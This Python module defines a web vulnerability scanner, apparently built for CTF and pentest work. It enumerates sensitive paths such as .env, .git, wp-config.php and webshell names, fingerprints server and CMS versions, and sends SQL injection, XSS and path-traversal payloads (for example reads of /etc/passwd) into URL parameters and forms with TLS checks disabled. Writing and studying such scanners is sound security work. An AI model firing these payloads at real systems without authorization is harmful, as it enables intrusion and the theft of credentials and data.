#!/usr/bin/env python3
"""
Web Scanner Module
Directory enumeration, SQL injection detection, XSS, etc.
"""

import requests
import threading
import queue
from urllib.parse import urljoin, urlparse
from typing import List, Dict, Optional, Set
import re
import time
from bs4 import BeautifulSoup
import ssl
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# Отключаем предупреждения о SSL
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)


class WebScanner:
    """Web application scanner for directories, vulnerabilities, etc."""
    
    def __init__(self, timeout: int = 5, threads: int = 20):
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Common directories for enumeration
        # Common directories for enumeration (расширенный список)
        self.common_dirs = [
            # Стандартные
            'admin', 'login', 'wp-admin', 'administrator', 'backup', 'backups',
            'config', 'conf', 'database', 'db', 'sql', 'dump', 'temp', 'tmp',
            'logs', 'error_log', 'test', 'tests', 'phpmyadmin', 'mysql',
            'api', 'v1', 'v2', 'old', 'new', 'dev', 'development', 'staging',
            '.git', '.env', '.svn', '.htaccess', '.htpasswd', 'robots.txt',
            'sitemap.xml', 'crossdomain.xml', 'clientaccesspolicy.xml',
            
            # Дополнительные для CTF
            'site', 'buscar', 'search', 'page', 'index', 'main', 'home',
            'upload', 'uploads', 'files', 'download', 'images', 'css', 'js',
            'include', 'includes', 'inc', 'lib', 'libs', 'vendor',
            'cgi-bin', 'cgi', 'pl', 'cgi-bin/admin',
            'backup.zip', 'backup.tar.gz', 'old.zip', 'backup.sql', 'dump.sql',
            'shell', 'cmd', 'exec', 'run', 'test.php', 'info.php', 'phpinfo.php',
            'shell.php', 'cmd.php', 'backdoor.php', 'webshell.php',
            
            # Для Wordpress
            'wp-content', 'wp-includes', 'wp-admin', 'wp-config.php', 'wp-config.php.bak',
            
            # Для Joomla
            'administrator', 'components', 'modules', 'plugins', 'cache',
            
            # Для Drupal
            'sites', 'modules', 'themes', 'profiles',
            
            # Для CTF специфичные
            'flag', 'flags', 'secret', 'hidden', 'private', 'protected',
            'notes', 'todo', 'readme', 'README', 'CHANGELOG', 'LICENSE',
            'shellshock', 'cgi-bin/test.cgi', 'cgi-bin/php', 'cgi-bin/bash'
        ]
        
        # SQL injection payloads
        self.sql_payloads = [
            "'", "\"", "1' OR '1'='1", "1' OR 1=1--", "1' UNION SELECT NULL--",
            "1' UNION SELECT NULL,NULL--", "' OR '1'='1'/*", "admin'--",
            "1' AND SLEEP(5)--", "1' AND BENCHMARK(1000000,MD5('a'))--",
            "' OR 1=1#", "' OR 1=1--", "1' AND '1'='1", "' OR '1'='1'"
        ]
        
        # XSS payloads
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<body onload=alert('XSS')>",
            "<input type=\"text\" value=\"XSS\" onfocus=\"alert('XSS')\">",
            "';alert('XSS');//",
            "\"><script>alert('XSS')</script>",
            "<ScRiPt>alert('XSS')</ScRiPt>"
        ]
        
        # LFI payloads
        self.lfi_payloads = [
            "../../../../etc/passwd",
            "..\\..\\..\\..\\windows\\win.ini",
            "../../../etc/passwd%00",
            "../../../../../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        ]
        
        # Path traversal patterns
        self.path_traversal_patterns = [
            r"root:x:\d+:\d+:",  # /etc/passwd pattern
            r"\[fonts\]",  # win.ini pattern
            r"Microsoft Windows",  # Windows OS detection
            r"Linux version"  # Linux detection
        ]
    
    def scan_website(self, url: str, scan_dirs: bool = True, scan_sql: bool = True,
                     scan_xss: bool = True, scan_lfi: bool = True) -> Dict:
        """
        Comprehensive website scan
        
        Args:
            url: Target URL
            scan_dirs: Enumerate directories
            scan_sql: Test for SQL injection
            scan_xss: Test for XSS
            scan_lfi: Test for LFI
        
        Returns:
            Dictionary with scan results
        """
        if not url.startswith('http'):
            url = 'http://' + url
        
        results = {
            'url': url,
            'directories': [],
            'sql_vulnerabilities': [],
            'xss_vulnerabilities': [],
            'lfi_vulnerabilities': [],
            'technologies': [],
            'forms': [],
            'headers': {},
            'robots_txt': None,
            'sitemap': None,
            'backup_files': []
        }
        
        print(f"\n[*] Starting web scan on {url}")
        print("-" * 60)
        
        # Get basic information
        try:
            response = self.session.get(url, timeout=self.timeout, verify=False)
            results['headers'] = dict(response.headers)
            results['status_code'] = response.status_code
            results['title'] = self._get_title(response.text)
            
            # Detect technologies
            results['technologies'] = self._detect_technologies(response.headers, response.text)
            
            # Find forms
            results['forms'] = self._extract_forms(response.text, url)
            
            print(f"[+] Status: {response.status_code}")
            print(f"[+] Title: {results['title']}")
            print(f"[+] Technologies: {', '.join(results['technologies']) if results['technologies'] else 'Unknown'}")
            
        except Exception as e:
            print(f"[-] Failed to connect: {e}")
            return results
        
        # Directory enumeration
        if scan_dirs:
            print("\n[*] Enumerating directories...")
            results['directories'] = self.enumerate_directories(url)
        
        # SQL injection scan
        if scan_sql:
            print("\n[*] Testing for SQL injection...")
            results['sql_vulnerabilities'] = self.test_sql_injection(url, results['forms'])
        
        # XSS scan
        if scan_xss:
            print("\n[*] Testing for XSS vulnerabilities...")
            results['xss_vulnerabilities'] = self.test_xss(url, results['forms'])
        
        # LFI scan
        if scan_lfi:
            print("\n[*] Testing for LFI vulnerabilities...")
            results['lfi_vulnerabilities'] = self.test_lfi(url)
        
        # Check robots.txt
        results['robots_txt'] = self._check_robots_txt(url)
        
        # Check for backup files
        results['backup_files'] = self._check_backup_files(url)
        
        return results
    
    def enumerate_directories(self, url: str) -> List[Dict]:
        """Enumerate common directories"""
        found_dirs = []
        dir_queue = queue.Queue()
        
        for directory in self.common_dirs:
            dir_queue.put(directory)
        
        def worker():
            while not dir_queue.empty():
                try:
                    directory = dir_queue.get_nowait()
                except:
                    break
                
                test_url = urljoin(url, directory)
                try:
                    response = self.session.get(test_url, timeout=self.timeout, verify=False)
                    
                    if response.status_code == 200:
                        found_dirs.append({
                            'path': directory,
                            'status': response.status_code,
                            'size': len(response.content)
                        })
                        print(f"  [+] Found: {directory} (200)")
                    elif response.status_code in [301, 302, 403]:
                        found_dirs.append({
                            'path': directory,
                            'status': response.status_code,
                            'size': len(response.content)
                        })
                        print(f"  [!] Found: {directory} ({response.status_code})")
                        
                except:
                    pass
        
        # Create threads
        threads_list = []
        for _ in range(min(self.threads, len(self.common_dirs))):
            t = threading.Thread(target=worker)
            t.start()
            threads_list.append(t)
        
        for t in threads_list:
            t.join()
        
        return found_dirs
    
    def test_sql_injection(self, url: str, forms: List[Dict]) -> List[Dict]:
        """Test for SQL injection vulnerabilities"""
        vulnerabilities = []
        
        # Test URL parameters
        parsed = urlparse(url)
        if parsed.query:
            for param in parsed.query.split('&'):
                param_name = param.split('=')[0]
                for payload in self.sql_payloads[:10]:  # Test first 10 payloads
                    test_url = f"{url}&{param_name}={payload}"
                    try:
                        response = self.session.get(test_url, timeout=self.timeout, verify=False)
                        
                        # Check for SQL errors
                        if self._check_sql_error(response.text):
                            vulnerabilities.append({
                                'type': 'SQL Injection (URL Parameter)',
                                'parameter': param_name,
                                'payload': payload,
                                'url': test_url
                            })
                            print(f"  [!] SQL injection found in parameter: {param_name}")
                            break
                    except:
                        pass
        
        # Test forms
        for form in forms:
            for payload in self.sql_payloads:
                if self._test_form_injection(form, payload, 'sql'):
                    vulnerabilities.append({
                        'type': 'SQL Injection (Form)',
                        'form_action': form['action'],
                        'payload': payload,
                        'method': form['method']
                    })
                    print(f"  [!] SQL injection found in form: {form['action']}")
                    break
        
        return vulnerabilities
    
    def test_xss(self, url: str, forms: List[Dict]) -> List[Dict]:
        """Test for XSS vulnerabilities"""
        vulnerabilities = []
        
        # Test URL parameters
        parsed = urlparse(url)
        if parsed.query:
            for param in parsed.query.split('&'):
                param_name = param.split('=')[0]
                for payload in self.xss_payloads[:5]:
                    test_url = f"{url}&{param_name}={payload}"
                    try:
                        response = self.session.get(test_url, timeout=self.timeout, verify=False)
                        
                        if payload in response.text:
                            vulnerabilities.append({
                                'type': 'Reflected XSS (URL Parameter)',
                                'parameter': param_name,
                                'payload': payload,
                                'url': test_url
                            })
                            print(f"  [!] XSS found in parameter: {param_name}")
                            break
                    except:
                        pass
        
        # Test forms
        for form in forms:
            for payload in self.xss_payloads:
                if self._test_form_injection(form, payload, 'xss'):
                    vulnerabilities.append({
                        'type': 'Stored XSS (Form)',
                        'form_action': form['action'],
                        'payload': payload,
                        'method': form['method']
                    })
                    print(f"  [!] XSS found in form: {form['action']}")
                    break
        
        return vulnerabilities
    
    def test_lfi(self, url: str) -> List[Dict]:
        """Test for Local File Inclusion vulnerabilities"""
        vulnerabilities = []
        
        parsed = urlparse(url)
        if parsed.query:
            for param in parsed.query.split('&'):
                param_name = param.split('=')[0]
                for payload in self.lfi_payloads:
                    test_url = f"{url}&{param_name}={payload}"
                    try:
                        response = self.session.get(test_url, timeout=self.timeout, verify=False)
                        
                        # Check for file inclusion patterns
                        for pattern in self.path_traversal_patterns:
                            if re.search(pattern, response.text, re.IGNORECASE):
                                vulnerabilities.append({
                                    'type': 'Local File Inclusion',
                                    'parameter': param_name,
                                    'payload': payload,
                                    'url': test_url,
                                    'evidence': pattern
                                })
                                print(f"  [!] LFI found in parameter: {param_name}")
                                break
                    except:
                        pass
        
        return vulnerabilities
    
    def _test_form_injection(self, form: Dict, payload: str, injection_type: str) -> bool:
        """Test form for injection vulnerabilities"""
        try:
            data = {}
            for field in form['fields']:
                data[field['name']] = payload
            
            if form['method'].lower() == 'post':
                response = self.session.post(form['action'], data=data, timeout=self.timeout, verify=False)
            else:
                response = self.session.get(form['action'], params=data, timeout=self.timeout, verify=False)
            
            if injection_type == 'sql':
                return self._check_sql_error(response.text)
            elif injection_type == 'xss':
                return payload in response.text
            
        except:
            pass
        
        return False
    
    def _check_sql_error(self, text: str) -> bool:
        """Check for SQL error messages in response"""
        sql_errors = [
            "SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL", "SQLite",
            "Unclosed quotation mark", "Microsoft OLE DB", "ODBC SQL Server Driver",
            "You have an error in your SQL syntax", "Warning: mysql_", 
            "Division by zero", "Unknown column", "pg_query"
        ]
        
        for error in sql_errors:
            if error.lower() in text.lower():
                return True
        return False
    
    def _get_title(self, html: str) -> str:
        """Extract page title from HTML"""
        match = re.search(r'<title>(.*?)</title>', html, re.IGNORECASE)
        return match.group(1) if match else "No title"
    
    def _detect_technologies(self, headers: Dict, html: str) -> List[str]:
        """Detect web technologies used with versions"""
        technologies = []
        
        # Server detection with version
        if 'server' in headers:
            server = headers['server']
            technologies.append(f"Server: {server}")
            
            # Парсим версию Apache
            if 'Apache' in server:
                match = re.search(r'Apache/(\d+\.\d+\.\d+)', server)
                if match:
                    technologies.append(f"Apache Version: {match.group(1)}")
            
            # Парсим версию nginx
            elif 'nginx' in server:
                match = re.search(r'nginx/(\d+\.\d+\.\d+)', server)
                if match:
                    technologies.append(f"nginx Version: {match.group(1)}")
            
            # IIS
            elif 'IIS' in server:
                match = re.search(r'IIS/(\d+\.\d+)', server)
                if match:
                    technologies.append(f"IIS Version: {match.group(1)}")
        
        # Framework detection with version
        if 'X-Powered-By' in headers:
            powered_by = headers['X-Powered-By']
            technologies.append(f"Framework: {powered_by}")
            
            # PHP version
            if 'PHP' in powered_by:
                match = re.search(r'PHP/(\d+\.\d+\.\d+)', powered_by)
                if match:
                    technologies.append(f"PHP Version: {match.group(1)}")
        
        # WordPress detection with version
        if '/wp-content/' in html or '/wp-includes/' in html:
            technologies.append("CMS: WordPress")
            
            # Ищем версию WordPress
            wp_version_match = re.search(r'meta name="generator" content="WordPress (\d+\.\d+\.\d+)"', html)
            if wp_version_match:
                technologies.append(f"WordPress Version: {wp_version_match.group(1)}")
        
        # Drupal detection
        if 'Drupal' in html or 'drupal' in headers.get('x-generator', ''):
            technologies.append("CMS: Drupal")
            drupal_version_match = re.search(r'Drupal (\d+\.\d+\.\d+)', html)
            if drupal_version_match:
                technologies.append(f"Drupal Version: {drupal_version_match.group(1)}")
        
        # Joomla detection
        if '/media/system/js/' in html or 'joomla' in html.lower():
            technologies.append("CMS: Joomla")
            joomla_version_match = re.search(r'Joomla! (\d+\.\d+\.\d+)', html)
            if joomla_version_match:
                technologies.append(f"Joomla Version: {joomla_version_match.group(1)}")
        
        # jQuery detection with version
        if 'jquery' in html.lower():
            technologies.append("jQuery")
            jquery_match = re.search(r'jquery[.-](\d+\.\d+\.\d+)', html.lower())
            if jquery_match:
                technologies.append(f"jQuery Version: {jquery_match.group(1)}")
        
        # Bootstrap detection
        if 'bootstrap' in html.lower():
            technologies.append("Bootstrap")
            bootstrap_match = re.search(r'bootstrap[.-](\d+\.\d+\.\d+)', html.lower())
            if bootstrap_match:
                technologies.append(f"Bootstrap Version: {bootstrap_match.group(1)}")
        
        return technologies
    
    def _extract_forms(self, html: str, base_url: str) -> List[Dict]:
        """Extract all forms from HTML"""
        forms = []
        soup = BeautifulSoup(html, 'html.parser')
        
        for form in soup.find_all('form'):
            action = form.get('action', '')
            if action:
                action = urljoin(base_url, action)
            else:
                action = base_url
            
            method = form.get('method', 'get').lower()
            fields = []
            
            for input_tag in form.find_all(['input', 'textarea', 'select']):
                field_name = input_tag.get('name')
                if field_name:
                    fields.append({
                        'name': field_name,
                        'type': input_tag.get('type', 'text')
                    })
            
            forms.append({
                'action': action,
                'method': method,
                'fields': fields
            })
        
        return forms
    
    def _check_robots_txt(self, url: str) -> Optional[str]:
        """Check for robots.txt file"""
        robots_url = urljoin(url, '/robots.txt')
        try:
            response = self.session.get(robots_url, timeout=self.timeout, verify=False)
            if response.status_code == 200:
                print(f"[+] Found robots.txt")
                return response.text[:500]  # Return first 500 chars
        except:
            pass
        return None
    
    def _check_backup_files(self, url: str) -> List[str]:
        """Check for common backup files"""
        backup_extensions = ['.bak', '.backup', '.old', '.save', '.swp', '~']
        backup_files = []
        
        for ext in backup_extensions:
            test_url = urljoin(url, f"index{ext}")
            try:
                response = self.session.get(test_url, timeout=self.timeout, verify=False)
                if response.status_code == 200:
                    backup_files.append(test_url)
                    print(f"[+] Found backup file: {test_url}")
            except:
                pass
        
        return backup_files